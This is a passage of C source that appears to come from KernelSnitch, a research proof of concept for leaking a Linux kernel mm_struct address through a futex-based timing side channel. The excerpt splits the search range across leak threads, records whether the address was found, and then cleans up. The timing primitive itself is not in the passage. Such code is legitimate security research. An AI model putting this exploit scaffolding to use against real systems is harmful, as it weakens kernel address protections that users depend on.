        mm_leak_arg->range.start =
            ks->identity_start + ks->identity_diff*i;
        mm_leak_arg->range.end = i + 1 == ks->thread_cnt
            ? ks->identity_end
            : ks->identity_start + ks->identity_diff*(i+1);
        if (ks->exact_identity_partition) {
            size_t slab_size = KS_PAGE_SIZE << ks->mm_slab_order;
            mm_leak_arg->range.start &= ~(slab_size - 1);
            mm_leak_arg->range.end &= ~(slab_size - 1);
            if (mm_leak_arg->range.start < ks->identity_start)
                mm_leak_arg->range.start = ks->identity_start;
            if (mm_leak_arg->range.end > ks->identity_end)
                mm_leak_arg->range.end = ks->identity_end;
        } else {
            if ((mm_leak_arg->range.start % COARSE_SZ) != 0)
                mm_leak_arg->range.start = (mm_leak_arg->range.start & ~(COARSE_SZ - 1));
            if ((mm_leak_arg->range.end % COARSE_SZ )!= 0)
                mm_leak_arg->range.end = ((mm_leak_arg->range.end & ~(COARSE_SZ - 1)) + COARSE_SZ);
        }
#else
        mm_leak_arg->range.start = IDENTITY_START + ks->identity_diff*i;
        mm_leak_arg->range.end = IDENTITY_START + ks->identity_diff*(i+1);
        if ((mm_leak_arg->range.start % COARSE_SZ) != 0)
            mm_leak_arg->range.start = (mm_leak_arg->range.start & ~(COARSE_SZ - 1));
        if ((mm_leak_arg->range.end % COARSE_SZ )!= 0)
            mm_leak_arg->range.end = ((mm_leak_arg->range.end & ~(COARSE_SZ - 1)) + COARSE_SZ);
#endif
        if (mm_leak_arg->range.end <= mm_leak_arg->range.start) {
            free(mm_leak_arg);
            ks->tids[i] = 0;
            continue;
        }
        SYSCHK(pthread_create(&ks->tids[i], 0, __mm_leak, mm_leak_arg));
    }
    for (size_t i = 0; i < ks->thread_cnt; ++i)
        if (ks->tids[i])
            pthread_join(ks->tids[i], 0);
    ks->state = (ks->mm_struct == (size_t)-1) ? KERNELSNITCH_MM_NOT_FOUND : KERNELSNITCH_MM_FOUND;
}

/**
 * Cleanup phase for KernelSnitch
 * @arg ks: shared KernelSnitch state
 * @return the found mm_struct or -1 for not found
 */
size_t kernelsnitch_cleanup(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_MM_FOUND || ks->state == KERNELSNITCH_MM_NOT_FOUND), "wrong state\n");
    munmap((void *)ks->times, sizeof(size_t)*ks->total_futexes);
    ks->times = 0;
    munmap((void *)ks->tids, sizeof(pthread_t)*ks->thread_cnt);
    ks->tids = 0;
    munmap((void *)ks->futex_addrs, sizeof(size_t)*(ks->collisions + 1));
    ks->futex_addrs = 0;
    munmap((void *)ks->futexes, FUTEX_SZ);
    ks->futexes = 0;
    size_t ret = ks->mm_struct;
    if (ks->verbose) pr_info("done\n");
    munmap(ks, sizeof(struct kernelsnitch_shared_state));
    return ret;
}
